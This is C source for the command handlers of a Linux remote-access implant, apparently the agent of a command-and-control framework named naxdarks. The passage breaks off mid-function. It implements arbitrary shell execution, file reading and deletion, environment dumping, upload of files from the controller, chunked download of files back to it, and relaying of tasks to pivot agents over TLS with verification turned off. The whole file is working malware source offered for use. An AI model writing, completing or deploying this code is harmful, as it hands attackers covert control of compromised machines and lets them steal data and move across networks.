/* nax_linux/src/Commands/commands.c
 * Command handlers for the Linux naxdarks agent.
 * Each handler receives NaxTask* and must fill *out / *out_len.
 * Returns NAX_STATUS_OK (0x00) or NAX_STATUS_ERR (0x01).
 */

#include "nax_linux.h"
#include <pthread.h>
#include <openssl/ssl.h>
#include <openssl/err.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <signal.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <fcntl.h>
#include <time.h>
#include <stdarg.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>

/* forward declaration */
const char *nax_read_lenstr(const uint8_t *, uint32_t, uint32_t *, uint32_t *);

/* ===== output buffer helpers ===== */

typedef struct {
    uint8_t *buf;
    uint32_t len;
    uint32_t cap;
} OutBuf;

static int ob_append(OutBuf *ob, const void *data, uint32_t dlen)
{
    if (ob->len + dlen > ob->cap) {
        uint32_t new_cap = ob->cap + dlen + 4096;
        uint8_t *nb = realloc(ob->buf, new_cap);
        if (!nb) return -1;
        ob->buf = nb;
        ob->cap = new_cap;
    }
    memcpy(ob->buf + ob->len, data, dlen);
    ob->len += dlen;
    return 0;
}

static int ob_appendf(OutBuf *ob, const char *fmt, ...)
{
    char tmp[4096];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(tmp, sizeof(tmp), fmt, ap);
    va_end(ap);
    if (n <= 0) return 0;
    return ob_append(ob, tmp, (uint32_t)n);
}

/* ===== read args as NUL-terminated C string ===== */
static char *args_to_str(NaxTask *t)
{
    if (!t->args || t->args_len == 0) return NULL;
    /* args are len-prefixed; skip first 4 bytes (len) then read string */
    if (t->args_len < 4) return NULL;
    uint32_t off = 0;
    uint32_t sl  = 0;
    const char *s = nax_read_lenstr(t->args, t->args_len, &off, &sl);
    if (!s || sl == 0) return NULL;
    char *out = malloc(sl + 1);
    if (!out) return NULL;
    memcpy(out, s, sl);
    out[sl] = '\0';
    return out;
}

/* ===== cmd_whoami ===== */
static uint8_t cmd_whoami(NaxAgent *a, NaxTask *t,
                           uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    char buf[512];
    /* Resolve user/group name directly — avoids NSS dlopen in static builds */
    char user_name[64] = "unknown";
    char grp_name[64]  = "unknown";
    {
        uid_t uid = getuid();
        FILE *fp = fopen("/etc/passwd", "r");
        if (fp) {
            char line[256]; unsigned u;
            while (fgets(line, sizeof(line), fp))
                if (sscanf(line, "%63[^:]:%*[^:]:%u:", user_name, &u) == 2 && u == (unsigned)uid)
                    break;
            fclose(fp);
        }
    }
    {
        gid_t gid = getgid();
        FILE *fp = fopen("/etc/group", "r");
        if (fp) {
            char line[256]; unsigned g;
            while (fgets(line, sizeof(line), fp))
                if (sscanf(line, "%63[^:]:%*[^:]:%u:", grp_name, &g) == 2 && g == (unsigned)gid)
                    break;
            fclose(fp);
        }
    }
    const char *user = user_name;
    const char *grp  = grp_name;

    int n = snprintf(buf, sizeof(buf),
        "User:  %s (uid=%u)\n"
        "Group: %s (gid=%u)\n"
        "Euid:  %u\n"
        "Egid:  %u\n",
        user, (unsigned)getuid(),
        grp,  (unsigned)getgid(),
        (unsigned)geteuid(),
        (unsigned)getegid());

    if (n > 0) {
        *out = malloc((uint32_t)n);
        if (*out) { memcpy(*out, buf, (uint32_t)n); *out_len = (uint32_t)n; }
    }
    return NAX_STATUS_OK;
}

/* ===== cmd_pwd ===== */
static uint8_t cmd_pwd(NaxAgent *a, NaxTask *t,
                        uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    char buf[4096];
    if (!getcwd(buf, sizeof(buf))) {
        const char *err = strerror(errno);
        *out = (uint8_t *)strdup(err);
        *out_len = strlen(err);
        return NAX_STATUS_ERR;
    }
    size_t n = strlen(buf);
    *out = malloc(n); if (*out) { memcpy(*out, buf, n); *out_len = (uint32_t)n; }
    return NAX_STATUS_OK;
}

/* ===== cmd_cd ===== */
static uint8_t cmd_cd(NaxAgent *a, NaxTask *t,
                       uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    if (!path) {
        const char *h = getenv("HOME");
        if (!h) h = "/";
        chdir(h);
        *out = (uint8_t *)strdup(h);
        *out_len = strlen(h);
        return NAX_STATUS_OK;
    }
    if (chdir(path) < 0) {
        char buf[512];
        snprintf(buf, sizeof(buf), "cd: %s: %s", path, strerror(errno));
        free(path);
        *out = (uint8_t *)strdup(buf);
        *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    free(path);
    return cmd_pwd(a, t, out, out_len);
}

/* ===== cmd_ls ===== */
static uint8_t cmd_ls(NaxAgent *a, NaxTask *t,
                       uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    const char *dir_path = path ? path : ".";

    DIR *d = opendir(dir_path);
    if (!d) {
        char buf[512];
        snprintf(buf, sizeof(buf), "ls: %s: %s", dir_path, strerror(errno));
        if (path) free(path);
        *out = (uint8_t *)strdup(buf);
        *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }

    OutBuf ob = {0};
    ob_appendf(&ob, "%-8s  %-10s  %-20s  %s\n",
               "Type", "Size", "Last Modified", "Name");
    ob_appendf(&ob, "%-8s  %-10s  %-20s  %s\n",
               "----", "----", "-------------", "----");

    struct dirent *ent;
    while ((ent = readdir(d)) != NULL) {
        if (strcmp(ent->d_name, ".") == 0 || strcmp(ent->d_name, "..") == 0)
            continue;

        char full[4096];
        snprintf(full, sizeof(full), "%s/%s", dir_path, ent->d_name);

        struct stat st;
        if (lstat(full, &st) < 0) continue;

        const char *type;
        if      (S_ISDIR(st.st_mode))  type = "dir";
        else if (S_ISLNK(st.st_mode))  type = "link";
        else if (S_ISREG(st.st_mode))  type = "file";
        else                            type = "other";

        char timebuf[32] = {0};
        struct tm *tm = localtime(&st.st_mtime);
        if (tm) strftime(timebuf, sizeof(timebuf), "%Y-%m-%d %H:%M:%S", tm);

        ob_appendf(&ob, "%-8s  %-10lld  %-20s  %s\n",
                   type, (long long)st.st_size, timebuf, ent->d_name);
    }
    closedir(d);
    if (path) free(path);

    *out = ob.buf;
    *out_len = ob.len;
    return NAX_STATUS_OK;
}

/* ===== cmd_mkdir ===== */
static uint8_t cmd_mkdir(NaxAgent *a, NaxTask *t,
                          uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    if (!path) { *out = (uint8_t *)strdup("mkdir: path required"); *out_len = 20; return NAX_STATUS_ERR; }
    if (mkdir(path, 0755) < 0) {
        char buf[512];
        snprintf(buf, sizeof(buf), "mkdir: %s: %s", path, strerror(errno));
        free(path);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    char buf[512];
    snprintf(buf, sizeof(buf), "Directory created: %s", path);
    free(path);
    *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
    return NAX_STATUS_OK;
}

/* ===== cmd_rmdir ===== */
static uint8_t cmd_rmdir(NaxAgent *a, NaxTask *t,
                          uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    if (!path) { *out = (uint8_t *)strdup("rmdir: path required"); *out_len = 20; return NAX_STATUS_ERR; }
    if (rmdir(path) < 0) {
        char buf[512];
        snprintf(buf, sizeof(buf), "rmdir: %s: %s", path, strerror(errno));
        free(path);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    char buf[512];
    snprintf(buf, sizeof(buf), "Removed: %s", path);
    free(path);
    *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
    return NAX_STATUS_OK;
}

/* ===== cmd_rm ===== */
static uint8_t cmd_rm(NaxAgent *a, NaxTask *t,
                       uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    if (!path) { *out = (uint8_t *)strdup("rm: path required"); *out_len = 17; return NAX_STATUS_ERR; }
    if (unlink(path) < 0) {
        char buf[512];
        snprintf(buf, sizeof(buf), "rm: %s: %s", path, strerror(errno));
        free(path);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    char buf[512];
    snprintf(buf, sizeof(buf), "Removed: %s", path);
    free(path);
    *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
    return NAX_STATUS_OK;
}

/* ===== cmd_cat ===== */
static uint8_t cmd_cat(NaxAgent *a, NaxTask *t,
                        uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *path = args_to_str(t);
    if (!path) { *out = (uint8_t *)strdup("cat: path required"); *out_len = 18; return NAX_STATUS_ERR; }

    FILE *f = fopen(path, "rb");
    if (!f) {
        char buf[512];
        snprintf(buf, sizeof(buf), "cat: %s: %s", path, strerror(errno));
        free(path);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    free(path);

    OutBuf ob = {0};
    uint8_t tmp[4096];
    size_t r;
    while ((r = fread(tmp, 1, sizeof(tmp), f)) > 0)
        ob_append(&ob, tmp, (uint32_t)r);
    fclose(f);

    *out = ob.buf; *out_len = ob.len;
    return NAX_STATUS_OK;
}

/* ===== cmd_shell (/bin/sh -c cmd) ===== */
static uint8_t cmd_shell(NaxAgent *a, NaxTask *t,
                          uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *cmd = args_to_str(t);
    if (!cmd) { *out = (uint8_t *)strdup("shell: command required"); *out_len = 23; return NAX_STATUS_ERR; }

    int pipefd[2];
    if (pipe(pipefd) < 0) { free(cmd); return NAX_STATUS_ERR; }

    pid_t pid = fork();
    if (pid < 0) {
        free(cmd); close(pipefd[0]); close(pipefd[1]);
        return NAX_STATUS_ERR;
    }
    if (pid == 0) {
        /* child */
        close(pipefd[0]);
        dup2(pipefd[1], STDOUT_FILENO);
        dup2(pipefd[1], STDERR_FILENO);
        close(pipefd[1]);
        execl("/bin/sh", "/bin/sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }

    /* parent */
    close(pipefd[1]);
    free(cmd);

    OutBuf ob = {0};
    uint8_t tmp[4096];
    ssize_t r;
    while ((r = read(pipefd[0], tmp, sizeof(tmp))) > 0)
        ob_append(&ob, tmp, (uint32_t)r);
    close(pipefd[0]);

    int status;
    waitpid(pid, &status, 0);

    *out = ob.buf; *out_len = ob.len;
    return NAX_STATUS_OK;
}

/* ===== cmd_ps — runs "ps auxf" for full process tree ===== */
static uint8_t cmd_ps(NaxAgent *a, NaxTask *t,
                       uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    FILE *fp = popen("ps auxf 2>&1", "r");
    if (!fp) {
        const char *msg = "ps: popen failed";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    OutBuf ob = {0};
    char buf[4096];
    while (fgets(buf, sizeof(buf), fp))
        ob_append(&ob, (uint8_t *)buf, (uint32_t)strlen(buf));
    pclose(fp);
    *out = ob.buf; *out_len = ob.len;
    return NAX_STATUS_OK;
}

/* ===== cmd_ifconfig — network interfaces ===== */
static uint8_t cmd_ifconfig(NaxAgent *a, NaxTask *t,
                              uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    /* Try ip addr first, fall back to ifconfig */
    FILE *fp = popen("ip addr 2>/dev/null || ifconfig 2>&1", "r");
    if (!fp) {
        const char *msg = "ifconfig: popen failed";
        *out = (uint8_t *)strdup(msg); *out_len = strlen(msg);
        return NAX_STATUS_ERR;
    }
    OutBuf ob = {0};
    char buf[4096];
    while (fgets(buf, sizeof(buf), fp))
        ob_append(&ob, (uint8_t *)buf, (uint32_t)strlen(buf));
    pclose(fp);
    *out = ob.buf; *out_len = ob.len;
    return NAX_STATUS_OK;
}

/* ===== cmd_ps_kill ===== */
static uint8_t cmd_ps_kill(NaxAgent *a, NaxTask *t,
                            uint8_t **out, uint32_t *out_len)
{
    (void)a;
    char *arg = args_to_str(t);
    if (!arg) { *out = (uint8_t *)strdup("kill: PID required"); *out_len = 18; return NAX_STATUS_ERR; }
    int pid = atoi(arg); free(arg);
    if (kill((pid_t)pid, SIGKILL) < 0) {
        char buf[256];
        snprintf(buf, sizeof(buf), "kill: %d: %s", pid, strerror(errno));
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    char buf[64];
    snprintf(buf, sizeof(buf), "Killed PID %d", pid);
    *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
    return NAX_STATUS_OK;
}

/* ===== cmd_env ===== */
extern char **environ;
static uint8_t cmd_env(NaxAgent *a, NaxTask *t,
                        uint8_t **out, uint32_t *out_len)
{
    (void)a; (void)t;
    OutBuf ob = {0};
    for (char **e = environ; *e; e++) {
        ob_append(&ob, (const uint8_t *)*e, strlen(*e));
        ob_append(&ob, (const uint8_t *)"\n", 1);
    }
    *out = ob.buf; *out_len = ob.len;
    return NAX_STATUS_OK;
}


/* ===== cmd_exit ===== */
static uint8_t cmd_exit(NaxAgent *a, NaxTask *t,
                         uint8_t **out, uint32_t *out_len)
{
    (void)t;
    a->running = false;
    *out = (uint8_t *)strdup("Exiting...");
    *out_len = 10;
    return NAX_STATUS_OK;
}

/* ===== upload (recv file from C2 → write to disk) ===== */
static uint8_t cmd_upload(NaxAgent *a, NaxTask *t,
                           uint8_t **out, uint32_t *out_len)
{
    (void)a;
    /*   args layout:
     *   u32 path_len + path
     *   u32 data_len + data
    */
    if (!t->args || t->args_len < 8) {
        *out = (uint8_t *)strdup("upload: bad args"); *out_len = 16;
        return NAX_STATUS_ERR;
    }
    uint32_t off = 0, sl = 0;
    const char *path = nax_read_lenstr(t->args, t->args_len, &off, &sl);
    if (!path || sl == 0) {
        *out = (uint8_t *)strdup("upload: no path"); *out_len = 15;
        return NAX_STATUS_ERR;
    }
    char *fpath = malloc(sl + 1);
    memcpy(fpath, path, sl); fpath[sl] = '\0';

    uint32_t dlen = 0;
    const char *data = nax_read_lenstr(t->args, t->args_len, &off, &dlen);
    if (!data && dlen > 0) {
        free(fpath);
        *out = (uint8_t *)strdup("upload: no data"); *out_len = 15;
        return NAX_STATUS_ERR;
    }

    FILE *f = fopen(fpath, "wb");
    if (!f) {
        char buf[512];
        snprintf(buf, sizeof(buf), "upload: %s: %s", fpath, strerror(errno));
        free(fpath);
        *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
        return NAX_STATUS_ERR;
    }
    if (dlen > 0) fwrite(data, 1, dlen, f);
    fclose(f);

    char buf[512];
    snprintf(buf, sizeof(buf), "Uploaded %u bytes to %s", dlen, fpath);
    free(fpath);
    *out = (uint8_t *)strdup(buf); *out_len = strlen(buf);
    return NAX_STATUS_OK;
}

/* ===== download (chunked, one chunk per heartbeat) ===== */
/*
 * Task args: [chunk_size(4LE)][path_len(4LE)][path]
 *   chunk_size == 0  → use NAX_DL_CHUNK_DEFAULT (512 KB)
 *   chunk_size clamped to [NAX_DL_CHUNK_MIN, NAX_DL_CHUNK_MAX]
 *
 * START result: [NAX_DL_START(1)][file_id(4LE)][file_size(4LE)][name_len(4LE)][name]
 */
static uint8_t cmd_download(NaxAgent *a, NaxTask *t,
                             uint8_t **out, uint32_t *out_len)
{
    if (!t->args || t->args_len < 4) {
        *out = (uint8_t *)strdup("download: args required");
        *out_len = 22; return NAX_STATUS_ERR;
    }

    /* Parse chunk_size (first 4 bytes) */
    uint32_t chunk_size = (uint32_t)t->args[0]        |
                          ((uint32_t)t->args[1] << 8)  |
                          ((uint32_t)t->args[2] << 16) |
                          ((uint32_t)t->args[3] << 24);

    /* Clamp chunk size */
    if (chunk_size == 0)
        chunk_size = NAX_DL_CHUNK_DEFAULT;
    if (chunk_size < NAX_DL_CHUNK_MIN)
        chunk_size = NAX_DL_CHUNK_MIN;
    if (chunk_size > NAX_DL_CHUNK_MAX)
        chunk_size = NAX_DL_CHUNK_MAX;

    /* Parse path (len-prefixed string after the 4 chunk_size bytes) */
    if (t->args_len < 8) {
        *out = (uint8_t *)strdup("download: path required");
        *out_len = 23; return NAX_STATUS_ERR;
    }
    uint32_t off = 4;
    uint32_t path_len = 0;
    const char *path_ptr = nax_read_lenstr(t->args, t->args_len, &off, &path_len);
    if (!path_ptr || path_len == 0) {
        *out = (uint8_t *)strdup("download: path required");
        *out_len = 23; return NAX_STATUS_ERR;
    }
    char path[4096];
    if (path_len >= sizeof(path)) path_len = sizeof(path) - 1;
    memcpy(path, path_ptr, path_len);
    path[path_len] = '\0';

    /* Open file */
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        char buf[512];
        snprintf(buf, sizeof(buf), "download: %s: %s", path, strerror(errno));
        *out = (uint8_t *)strdup(buf); *out_len = (uint32_t)strlen(buf);
        return NAX_STATUS_ERR;
    }

    /* Get file size */
    struct stat st;
    if (fstat(fd, &st) < 0 || !S_ISREG(st.st_mode)) {
        close(fd);
        *out = (uint8_t *)strdup("download: not a regular file");
        *out_len = 28; return NAX_STATUS_ERR;
    }
    uint32_t file_size = (uint32_t)st.st_size;

    /* Basename */
    const char *bn = strrchr(path, '/');
    bn = bn ? bn + 1 : path;
    uint32_t name_len = (uint32_t)strlen(bn);

    /* Generate random file_id */
    uint32_t file_id = 0;
    FILE *rf = fopen("/dev/urandom", "rb");
    if (rf) { fread(&file_id, 4, 1, rf); fclose(rf); }
    if (!file_id) file_id = (uint32_t)(uintptr_t)path ^ t->task_id;

    /* Register download node */
    NaxDownload *dl = (NaxDownload *)calloc(1, sizeof(NaxDownload));
    if (!dl) { close(fd); *out = (uint8_t *)strdup("download: nomem"); *out_len = 15; return NAX_STATUS_ERR; }
    dl->task_id   = t->task_id;
    dl->file_id   = file_id;
    dl->fd        = fd;
    dl->file_size = file_size;
    dl->bytes_sent = 0;
    dl->chunk_size = chunk_size;
    if (name_len >= sizeof(dl->filename)) name_len = sizeof(dl->filename) - 1;
    memcpy(dl->filename, bn, name_len);
    dl->filename[name_len] = '\0';
    dl->next = a->download_head;
    a->download_head = dl;

    /* Build START result: [NAX_DL_START(1)][file_id(4LE)][file_size(4LE)][name_len(4LE)][name] */
    uint32_t result_len = 1 + 4 + 4 + 4 + name_len;
    uint8_t *result = (uint8_t *)malloc(result_len);
    if (!result) {
        a->download_head = dl->next; close(fd); free(dl);
        *out = (uint8_t *)strdup("download: nomem"); *out_len = 15;
        return NAX_STATUS_ERR;
    }
    uint8_t *p = result;
    *p++ = NAX_DL_START;
    p[0]=(uint8_t)file_id;       p[1]=(uint8_t)(file_id>>8);
    p[2]=(uint8_t)(file_id>>16); p[3]=(uint8_t)(file_id>>24); p+=4;
    p[0]=(uint8_t)file_size;       p[1]=(uint8_t)(file_size>>8);
    p[2]=(uint8_t)(file_size>>16); p[3]=(uint8_t)(file_size>>24); p+=4;
    p[0]=(uint8_t)name_len;       p[1]=(uint8_t)(name_len>>8);
    p[2]=(uint8_t)(name_len>>16); p[3]=(uint8_t)(name_len>>24); p+=4;
    memcpy(p, bn, name_len);

    *out = result; *out_len = result_len;
    return NAX_STATUS_OK;
}

/* ===== nax_process_downloads — called each heartbeat cycle ===== */
/*
 * Sends one chunk per active download per heartbeat.
 * Output packed into a single result buffer:
 *   [taskId(4LE)][dataLen(4LE)][NAX_DL_CONTINUE(1)][fileId(4LE)][chunk_bytes]
 *   [taskId(4LE)][5(4LE)][NAX_DL_FINISH(1)][fileId(4LE)]
 * Returns total bytes written into out.
 */
uint32_t nax_process_downloads(NaxAgent *a, uint8_t *out, uint32_t out_cap)
{
    uint32_t off = 0;
    NaxDownload **pp = &a->download_head;

    while (*pp) {
        NaxDownload *dl = *pp;

        uint32_t chunk_sz = dl->chunk_size ? dl->chunk_size : NAX_DL_CHUNK_DEFAULT;
        uint32_t want = chunk_sz;
        if (dl->bytes_sent + want > dl->file_size)
            want = dl->file_size - dl->bytes_sent;

        /* Clamp want to available buffer space: header(8) + sub(1) + file_id(4) */
        uint32_t overhead = 8 + 1 + 4;
        if (off + overhead >= out_cap) { pp = &dl->next; continue; }
        uint32_t avail = out_cap - off - overhead;
        if (want > avail) want = avail;

        /* space: header(8) + sub(1) + file_id(4) + data(want) */
        uint32_t entry_sz = overhead + want;
        if (off + entry_sz > out_cap) { pp = &dl->next; continue; }

        ssize_t nread = 0;
        if (want > 0) {
            nread = read(dl->fd, out + off + 13, want);
            if (nread <= 0) {
                /* Read error — close and remove */
                close(dl->fd); *pp = dl->next; free(dl); continue;
            }
        }

        uint32_t data_len = 1 + 4 + (uint32_t)nread;
        /* taskId */
        out[off+0]=(uint8_t)dl->task_id;       out[off+1]=(uint8_t)(dl->task_id>>8);
        out[off+2]=(uint8_t)(dl->task_id>>16); out[off+3]=(uint8_t)(dl->task_id>>24);
        /* dataLen */
        out[off+4]=(uint8_t)data_len;       out[off+5]=(uint8_t)(data_len>>8);
        out[off+6]=(uint8_t)(data_len>>16); out[off+7]=(uint8_t)(data_len>>24);
        /* sub + fileId */
        out[off+8] =NAX_DL_CONTINUE;
        out[off+9] =(uint8_t)dl->file_id;        out[off+10]=(uint8_t)(dl->file_id>>8);
        out[off+11]=(uint8_t)(dl->file_id>>16);  out[off+12]=(uint8_t)(dl->file_id>>24);
        /* chunk data starts at off+13 */
        off += 8 + 1 + 4 + (uint32_t)nread;

        dl->bytes_sent += (uint32_t)nread;

        if (dl->bytes_sent >= dl->file_size) {
            /* FINISH entry: 8 header + 1 sub + 4 file_id = 13 bytes */
            if (off + 13 <= out_cap) {
                uint32_t tid = dl->task_id, fid = dl->file_id;
                out[off+0]=(uint8_t)tid;   out[off+1]=(uint8_t)(tid>>8);
                out[off+2]=(uint8_t)(tid>>16); out[off+3]=(uint8_t)(tid>>24);
                out[off+4]=5; out[off+5]=0; out[off+6]=0; out[off+7]=0;
                out[off+8]=NAX_DL_FINISH;
                out[off+9]=(uint8_t)fid;   out[off+10]=(uint8_t)(fid>>8);
                out[off+11]=(uint8_t)(fid>>16); out[off+12]=(uint8_t)(fid>>24);
                off += 13;
            }
            close(dl->fd); *pp = dl->next; free(dl); continue;
        }

        pp = &dl->next;
    }
    return off;
}

/* ===== download_cancel — cancela una descarga activa por task_id ===== */
/*
 * Args: [task_id(4LE)]
 * Busca el nodo NaxDownload con ese task_id en download_head,
 * cierra el fd y lo elimina de la lista.
 */
static uint8_t cmd_download_cancel(NaxAgent *a, NaxTask *t,
                                    uint8_t **out, uint32_t *out_len)
{
    if (!t->args || t->args_len < 4) {
        *out = (uint8_t *)strdup("download_cancel: task_id required");
        *out_len = 33; return NAX_STATUS_ERR;
    }

    uint32_t cancel_id = (uint32_t)t->args[0]        |
                         ((uint32_t)t->args[1] << 8)  |
                         ((uint32_t)t->args[2] << 16) |
                         ((uint32_t)t->args[3] << 24);

    NaxDownload **pp = &a->download_head;
    while (*pp) {
        NaxDownload *dl = *pp;
        if (dl->task_id == cancel_id) {
            close(dl->fd);
            *pp = dl->next;
            free(dl);
            char msg[64];
            snprintf(msg, sizeof(msg), "download cancelled (task_id=%u)", cancel_id);
            *out = (uint8_t *)strdup(msg);
            *out_len = (uint32_t)strlen(msg);
            return NAX_STATUS_OK;
        }
        pp = &dl->next;
    }

    char msg[64];
    snprintf(msg, sizeof(msg), "download_cancel: task_id=%u not found", cancel_id);
    *out = (uint8_t *)strdup(msg);
    *out_len = (uint32_t)strlen(msg);
    return NAX_STATUS_ERR;
}

/* ===== ps_run (fork+exec, capture output) ===== */
static uint8_t cmd_ps_run(NaxAgent *a, NaxTask *t,
                           uint8_t **out, uint32_t *out_len)
{
    return cmd_shell(a, t, out, out_len);
}

/* ===== zip forward declaration (zip.c) ===== */
extern uint8_t nax_cmd_zip(NaxAgent *, NaxTask *, uint8_t **, uint32_t *);

/* ===== tunnel forward declarations (tunnel.c) ===== */
extern uint8_t nax_cmd_tunnel_connect_tcp(NaxAgent *, NaxTask *, uint8_t **, uint32_t *);
extern uint8_t nax_cmd_tunnel_write_tcp  (NaxAgent *, NaxTask *, uint8_t **, uint32_t *);
extern uint8_t nax_cmd_tunnel_close      (NaxAgent *, NaxTask *, uint8_t **, uint32_t *);
extern uint8_t nax_cmd_tunnel_reverse    (NaxAgent *, NaxTask *, uint8_t **, uint32_t *);
extern uint8_t nax_cmd_tunnel_pause      (NaxAgent *, NaxTask *, uint8_t **, uint32_t *);
extern uint8_t nax_cmd_tunnel_resume     (NaxAgent *, NaxTask *, uint8_t **, uint32_t *);

/* ===== pivot helpers ===== */

static NaxPivot *pivot_find(NaxAgent *a, uint32_t pivot_id)
{
    for (NaxPivot *p = a->pivot_head; p; p = p->next)
        if (p->pivot_id == pivot_id) return p;
    return NULL;
}

static void pivot_remove(NaxAgent *a, uint32_t pivot_id)
{
    NaxPivot **pp = &a->pivot_head;
    while (*pp) {
        NaxPivot *p = *pp;
        if (p->pivot_id == pivot_id) {
            if (p->ssl) { SSL_shutdown((SSL*)p->ssl); SSL_free((SSL*)p->ssl); }
            if (p->sock >= 0) close(p->sock);
            *pp = p->next;
            free(p);
            return;
        }
        pp = &p->next;
    }
}

static void pivot_add(NaxAgent *a, int sock, void *ssl, uint32_t pivot_id,
                      const uint8_t *child_key)
{
    NaxPivot *p = (NaxPivot *)malloc(sizeof(NaxPivot));
    if (!p) { if (ssl) { SSL_shutdown((SSL*)ssl); SSL_free((SSL*)ssl); } close(sock); return; }
    p->sock     = sock;
    p->ssl      = ssl;
    p->pivot_id = pivot_id;
    if (child_key)
        memcpy(p->aes_key, child_key, 16);
    else
        memcpy(p->aes_key, a->cfg.aes_key, 16); /* fallback: same key */
    p->next     = a->pivot_head;
    a->pivot_head = p;
}

/* ===== cmd_pivot_exec (0x37) ==============================================
 * Relay task data from C2 to the correct child pivot agent.
 * args: [pivot_id(4LE)][data_len(4LE)][data...]
 * ======================================================================== */
static uint8_t cmd_pivot_exec(NaxAgent *a, NaxTask *t,
                               uint8_t **out, uint32_t *out_len)
{
    *out     = NULL;
    *out_len = 0;

    if (!t->args || t->args_len < 8)
        return NAX_STATUS_OK;

    uint32_t pivot_id = (uint32_t)t->args[0] | ((uint32_t)t->args[1] << 8) |
                        ((uint32_t)t->args[2] << 16) | ((uint32_t)t->args[3] << 24);
    uint32_t data_len = (uint32_t)t->args[4] | ((uint32_t)t->args[5] << 8) |
                        ((uint32_t)t->args[6] << 16) | ((uint32_t)t->args[7] << 24);

    if (data_len == 0 || t->args_len < 8 + data_len)
        return NAX_STATUS_OK;

    NaxPivot *p = pivot_find(a, pivot_id);
    if (!p) return NAX_STATUS_OK;

    const uint8_t *data = t->args + 8;
    uint8_t hdr[4] = {
        (uint8_t)(data_len), (uint8_t)(data_len >> 8),
        (uint8_t)(data_len >> 16), (uint8_t)(data_len >> 24)
    };
    /* Send length header */
    {
        uint32_t hsent = 0;
        int retries = 0;
        while (hsent < 4) {
            ssize_t r = p->ssl
                ? SSL_write((SSL*)p->ssl, hdr + hsent, (int)(4 - hsent))
                : send(p->sock, hdr + hsent, 4 - hsent, MSG_NOSIGNAL);
            if (r > 0) { hsent += (uint32_t)r; retries = 0; continue; }
            if (p->ssl) {
                int e = SSL_get_error((SSL*)p->ssl, (int)r);
                if ((e == SSL_ERROR_WANT_WRITE || e == SSL_ERROR_WANT_READ) && ++retries < 100) { usleep(1000); continue; }
            }
            pivot_remove(a, pivot_id); return NAX_STATUS_OK;
        }
    }
    /* Send body */
    {
        uint32_t dsent = 0;
        int retries = 0;
        while (dsent < data_len) {
            ssize_t r = p->ssl
                ? SSL_write((SSL*)p->ssl, data + dsent, (int)(data_len - dsent))
                : send(p->sock, data + dsent, data_len - dsent, MSG_NOSIGNAL);
            if (r > 0) { dsent += (uint32_t)r; retries = 0; continue; }
            if (p->ssl) {
                int e = SSL_get_error((SSL*)p->ssl, (int)r);
                if ((e == SSL_ERROR_WANT_WRITE || e == SSL_ERROR_WANT_READ) && ++retries < 100) { usleep(1000); continue; }
            }
            pivot_remove(a, pivot_id); return NAX_STATUS_OK;
        }
    }
    return NAX_STATUS_OK;
}

/* helpers shared with tcp_bind.c — declared extern */
extern int tcp_recv_exact_pub(int sock, uint8_t *buf, uint32_t len);

/* ===== TLS client for connecting to bind agents ===== */
static SSL_CTX *g_link_ssl_ctx = NULL;
static pthread_once_t g_link_ssl_once = PTHREAD_ONCE_INIT;

static void _link_ssl_ctx_init(void) {
    g_link_ssl_ctx = SSL_CTX_new(TLS_client_method());
    if (!g_link_ssl_ctx) return;
    SSL_CTX_set_verify(g_link_ssl_ctx, SSL_VERIFY_NONE, NULL);
    SSL_CTX_set_mode(g_link_ssl_ctx, SSL_MODE_AUTO_RETRY);
}

static SSL *link_tls_connect(int sock) {
    pthread_once(&g_link_ssl_once, _link_ssl_ctx_init);
    if (!g_link_ssl_ctx) return NULL;
    SSL *ssl = SSL_new(g_link_ssl_ctx);
    if (!ssl) return NULL;
    SSL_set_fd(ssl, sock);
    if (SSL_connect(ssl) <= 0) {
        SSL_free(ssl);
        return NULL;
    }
    return ssl;
}

static int link_tls_lp_recv(SSL *ssl, uint8_t **out, uint32_t *out_len) {
    uint8_t hdr[4];
    int got = 0, retries = 0;
    while (got < 4) {
        int r = SSL_read(ssl, hdr + got, 4 - got);
        if (r > 0) { got += r; retries = 0; continue; }
        int e = SSL_get_error(ssl, r);
        if ((e == SSL_ERROR_WANT_READ || e == SSL_ERROR_WANT_WRITE) && ++retries < 100) { usleep(1000); continue; }
        return -1;
    }
    uint32_t len = (uint32_t)hdr[0] | ((uint32_t)hdr[1]<<8) |
                   ((uint32_t)hdr[2]<<16) | ((uint32_t)hdr[3]<<24);
    if (!len || len > NAX_IO_CAP) return -1;
    *out = malloc(len);
    if (!*out) return -1;
    got = 0; retries = 0;
    while ((uint32_t)got < len) {
